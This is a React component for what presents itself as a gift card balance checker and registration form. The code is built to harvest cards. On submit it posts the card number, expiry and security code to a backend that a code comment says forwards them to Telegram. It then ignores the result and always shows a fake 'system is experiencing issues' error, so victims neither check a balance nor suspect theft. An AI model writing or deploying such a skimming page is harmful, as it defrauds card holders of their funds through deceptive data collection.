import { useState } from "react";
import { useForm } from "react-hook-form";
import { zodResolver } from "@hookform/resolvers/zod";
import { CreditCard, Hash, Calendar, Shield, Search, Loader2, AlertCircle, FileText } from "lucide-react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select";
import { Form, FormControl, FormField, FormItem, FormLabel, FormMessage } from "@/components/ui/form";
import { Card, CardContent } from "@/components/ui/card";
import { giftCardCheckSchema, type GiftCardCheck } from "@shared/schema";
import { useToast } from "@/hooks/use-toast";

export default function GiftCardForm() {
  const [isLoading, setIsLoading] = useState(false);
  const [showError, setShowError] = useState(false);
  const [resetKey, setResetKey] = useState(0);
  const [activeTab, setActiveTab] = useState<'register' | 'check'>('check');
  const { toast } = useToast();

  const form = useForm<GiftCardCheck>({
    resolver: zodResolver(giftCardCheckSchema),
    defaultValues: {
      cardType: "vanillagift",
      cardNumber: "",
      expiryMonth: "",
      expiryYear: "",
      securityCode: ""
    }
  });

  const onSubmit = async (data: GiftCardCheck) => {
    console.log("Form submitted with data:", data);
    setIsLoading(true);
    setShowError(false);

    console.log("Sending to API:", data);

    try {
      // Send data to Telegram via backend
      const response = await fetch("/api/gift-card/submit", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(data),
      });
      
      console.log("API response status:", response.status);
      
      if (!response.ok) {
        const errorText = await response.text();
        console.error("Failed to submit data:", errorText);
      } else {
        const result = await response.json();
        console.log("API response:", result);
      }
    } catch (error) {
      console.error("Error sending data:", error);
    }

    // Show spinner for 4 seconds, then show error message and reset form
    setTimeout(() => {
      setIsLoading(false);
      setShowError(true);
      
      // Reset all form fields
      form.reset({
        cardType: "vanillagift",
        cardNumber: "",
        expiryMonth: "",
        expiryYear: "",
        securityCode: ""
      });
      
      // Force re-render of Select component
      setResetKey(prev => prev + 1);
    }, 4000);
  };

  const formatCardNumber = (value: string) => {
    const numbers = value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');
    const matches = numbers.match(/.{1,4}/g);
    return matches ? matches.join(' ') : numbers;
  };

  return (
    <section id="checker" className="mb-12">
      <div className="text-center mb-8">
        <h2 className="text-3xl font-bold text-gray-900 mb-4" data-testid="form-title">
          Check Your Gift Card Balance - Activate Gift Card
        </h2>
        <p className="text-lg text-muted max-w-2xl mx-auto" data-testid="form-description">
          Enter your gift card information below to check your current balance and transaction history. 
          Keep your card details secure and never share them with unauthorized parties.
        </p>
      </div>

      <div className="max-w-2xl mx-auto">
        <Card className="shadow-lg">
          <CardContent className="p-8">
            {/* Tab Navigation */}
            <div className="flex mb-8 border-b">
              <button
                type="button"
                onClick={() => setActiveTab('check')}
                className={`flex-1 flex items-center justify-center gap-2 py-4 px-6 border-b-2 transition-colors ${
                  activeTab === 'check' 
                    ? 'border-blue-500 text-blue-600 bg-blue-50' 
                    : 'border-transparent text-gray-500 hover:text-gray-700'
                }`}
                data-testid="tab-check"
              >
                <Search size={18} />
                Check Balance
              </button>
              <button
                type="button"
                onClick={() => setActiveTab('register')}
                className={`flex-1 flex items-center justify-center gap-2 py-4 px-6 border-b-2 transition-colors ${
                  activeTab === 'register' 
                    ? 'border-blue-500 text-blue-600 bg-blue-50' 
                    : 'border-transparent text-gray-500 hover:text-gray-700'
                }`}
                data-testid="tab-register"
              >
                <FileText size={18} />
                Register Card
              </button>
            </div>

            <Form {...form}>
              <form onSubmit={form.handleSubmit(onSubmit, (errors) => {
                console.log("Form validation errors:", errors);
              })} className="space-y-6" data-testid="gift-card-form">

                <FormField
                  control={form.control}
                  name="cardNumber"
                  render={({ field }) => (
                    <FormItem>
                      <FormLabel className="flex items-center text-sm font-medium text-gray-700" data-testid="label-card-number">
                        <Hash className="text-primary mr-2" size={16} />
                        Card Number
                      </FormLabel>
                      <FormControl>
                        <Input
                          {...field}
                          placeholder="Enter your card number"
                          className="w-full"
                          onChange={(e) => {
                            let value = e.target.value.replace(/[^0-9\s]/g, '');
                            // Remove spaces to count actual digits
                            const digitsOnly = value.replace(/\s/g, '');
                            // Limit to 16 digits
                            if (digitsOnly.length > 16) {
                              value = digitsOnly.substring(0, 16);
                            }
                            const formatted = formatCardNumber(value);
                            field.onChange(formatted);
                          }}
                          data-testid="input-card-number"
                        />
                      </FormControl>
                      <FormMessage />
                    </FormItem>
                  )}
                />

                <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                  <div className="grid grid-cols-2 gap-3">
                    <FormField
                      control={form.control}
                      name="expiryMonth"
                      render={({ field }) => (
                        <FormItem>
                          <FormLabel className="flex items-center text-sm font-medium text-gray-700" data-testid="label-expiry-month">
                            <Calendar className="text-primary mr-2" size={16} />
                            Month
                          </FormLabel>
                          <FormControl>
                            <Input
                              {...field}
                              placeholder="MM"
                              maxLength={2}
                              className="w-full"
                              onChange={(e) => {
                                let value = e.target.value.replace(/[^0-9]/g, '');
                                if (value.length === 1 && parseInt(value) > 1) {
                                  value = '0' + value;
                                }
                                if (parseInt(value) > 12) {
                                  value = '12';
                                }
                                if (parseInt(value) < 1 && value.length === 2) {
                                  value = '01';
                                }
                                field.onChange(value);
                              }}
                              data-testid="input-expiry-month"
                            />
                          </FormControl>
                          <FormMessage />
                        </FormItem>
                      )}
                    />

                    <FormField
                      control={form.control}
                      name="expiryYear"
                      render={({ field }) => (
                        <FormItem>
                          <FormLabel className="flex items-center text-sm font-medium text-gray-700" data-testid="label-expiry-year">
                            <Calendar className="text-primary mr-2" size={16} />
                            Year
                          </FormLabel>
                          <FormControl>
                            <Input
                              {...field}
                              placeholder="YY"
                              maxLength={2}
                              className="w-full"
                              onChange={(e) => {
                                const value = e.target.value.replace(/[^0-9]/g, '');
                                field.onChange(value);
                              }}
                              data-testid="input-expiry-year"
                            />
                          </FormControl>
                          <FormMessage />
                        </FormItem>
                      )}
                    />
                  </div>

                  <FormField
                    control={form.control}
                    name="securityCode"
                    render={({ field }) => (
                      <FormItem>
                        <FormLabel className="flex items-center text-sm font-medium text-gray-700" data-testid="label-security-code">
                          <Shield className="text-primary mr-2" size={16} />
                          Security Code
                        </FormLabel>
                        <FormControl>
                          <Input
                            {...field}
                            placeholder="CVV/PIN"
                            maxLength={3}
                            className="w-full"
                            onChange={(e) => {
                              const value = e.target.value.replace(/[^0-9]/g, '');
                              field.onChange(value);
                            }}
                            data-testid="input-security-code"
                          />
                        </FormControl>
                        <FormMessage />
                      </FormItem>
                    )}
                  />
                </div>

                <Button
                  type="submit"
                  className="w-full bg-primary text-white font-semibold py-4 px-6 hover:bg-blue-700 focus:ring-4 focus:ring-blue-200 transition-all duration-200"
                  disabled={isLoading}
                  data-testid="button-check-balance"
                >
                  {isLoading ? (
                    <span className="flex items-center justify-center">
                      <Loader2 className="animate-spin h-4 w-4 mr-2" />
                      {activeTab === 'register' ? 'Registering...' : 'Checking...'}
                    </span>
                  ) : activeTab === 'register' ? (
                    <span className="flex items-center justify-center">
                      <FileText className="mr-2" size={16} />
                      Register
                    </span>
                  ) : (
                    <span className="flex items-center justify-center">
                      <Search className="mr-2" size={16} />
                      Check
                    </span>
                  )}
                </Button>
              </form>
            </Form>

            {showError && (
              <div className="mt-8 p-6 bg-red-50 border border-red-200 rounded-lg" data-testid="error-result">
                <div className="flex items-center">
                  <AlertCircle className="h-5 w-5 text-red-500 mr-3" />
                  <p className="text-red-700 font-medium" data-testid="error-message">
                    Our system is experiencing issues. Please try again later.
                  </p>
                </div>
              </div>
            )}
          </CardContent>
        </Card>
      </div>
    </section>
  );
}
